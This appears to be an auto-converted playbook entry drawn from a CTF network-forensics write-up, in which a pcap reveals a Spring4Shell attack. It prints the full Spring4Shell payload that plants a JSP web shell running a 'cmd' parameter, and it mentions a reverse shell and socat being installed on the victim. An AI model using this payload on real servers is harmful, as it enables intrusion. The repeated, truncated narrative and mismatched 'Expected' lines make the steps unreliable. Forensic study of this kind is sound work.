---
id: challenge-wrong-spooky-season-cda7bb
name: Wrong Spooky Season
description: "I told them it was too soon and in the wrong season to deploy such a website, but they assured me that theming it properly would be enough to stop the ghosts from haunting us. I was wrong." Now there is an internal breach in the Spooky Network and you need to find out what happened. Analyze the the network traffic and find how the scary ghosts got in and what they did. Difficulty: Easy Overall difficulty for me: Very easy
category: forensics
triggers: [wrong spooky season, network_forensics, unknown, wrong, spooky, season]
tools: [socat, file, wireshark, cyberchef]
artifacts: [.zip, .pcap]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-87e85407a4b3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Wrong Spooky Season

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-87e85407a4b3.json` (`TECH-977AAF65FC030B44`)
**Source validation:** `imported`

## When to use

- Wrong Spooky Season
- network_forensics
- Unknown

## Steps

### 1. Find the flag

In this challenge, we can download a file! It's a pcap file! Let's open it in WireShark! That's a lot of HTTP packets! Let's filter HTTP all requests! The attacker ({target_ip}) looks like has sent a POST request, which uploaded a JSP reverse shell on the web server! In the second POST request, I see this: Let's URL decode that in CyberChef: After some googling, this is a Spring4Shell payload! In the last HTTP GET request, we can see that the threat actor is installing socat in the victim syst Documented artifact: ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# unzip forensics_wrong_spooky_season.zip Archive: forensics_wrong_spooky_season.zip inflating: capture.pcap ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# file capture.pcap capture.pcap: pcap capture file, microsecond ts (little-endian) - version 2.4 (Ethernet, capture length 262144)

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# wireshark capture.pcap

### 2. Find the flag (command 2)

In this challenge, we can download a file! It's a pcap file! Let's open it in WireShark! That's a lot of HTTP packets! Let's filter HTTP all requests! The attacker ({target_ip}) looks like has sent a POST request, which uploaded a JSP reverse shell on the web server! In the second POST request, I see this: Let's URL decode that in CyberChef: After some googling, this is a Spring4Shell payload! In the last HTTP GET request, we can see that the threat actor is installing socat in the victim syst

```bash
class.module.classLoader.resources.context.parent.pipeline.first.pattern=%{prefix}i java.io.InputStream in = %{c}i.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a = -1; byte[] b = new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } %{suffix}i&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=e4d1c32a56ca15b3&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# wireshark capture.pcap

### 3. Find the flag (command 3)

In this challenge, we can download a file! It's a pcap file! Let's open it in WireShark! That's a lot of HTTP packets! Let's filter HTTP all requests! The attacker ({target_ip}) looks like has sent a POST request, which uploaded a JSP reverse shell on the web server! In the second POST request, I see this: Let's URL decode that in CyberChef: After some googling, this is a Spring4Shell payload! In the last HTTP GET request, we can see that the threat actor is installing socat in the victim syst Documented artifact: ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# echo "==gC9FSI5tGMwA3cfRjd0o2Xz0GNjNjYfR3c1p2Xn5WMyBXNfRjd0o2eCRFS" | rev SFRCe2o0djRfNXByMW5nX2p1c3RfYjNjNG0zX2o0djRfc3AwMGt5ISF9Cg== ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# echo "==gC9FSI5tGMwA3cfRjd0o2Xz0GNjNjYfR3c1p2Xn5WMyBXNfRjd0o2eCRFS" | rev | base64 -d <REDACTED_FLAG>

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/Wrong-Spooky-Season] └─# wireshark capture.pcap

## Placeholders to review

`ROOT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
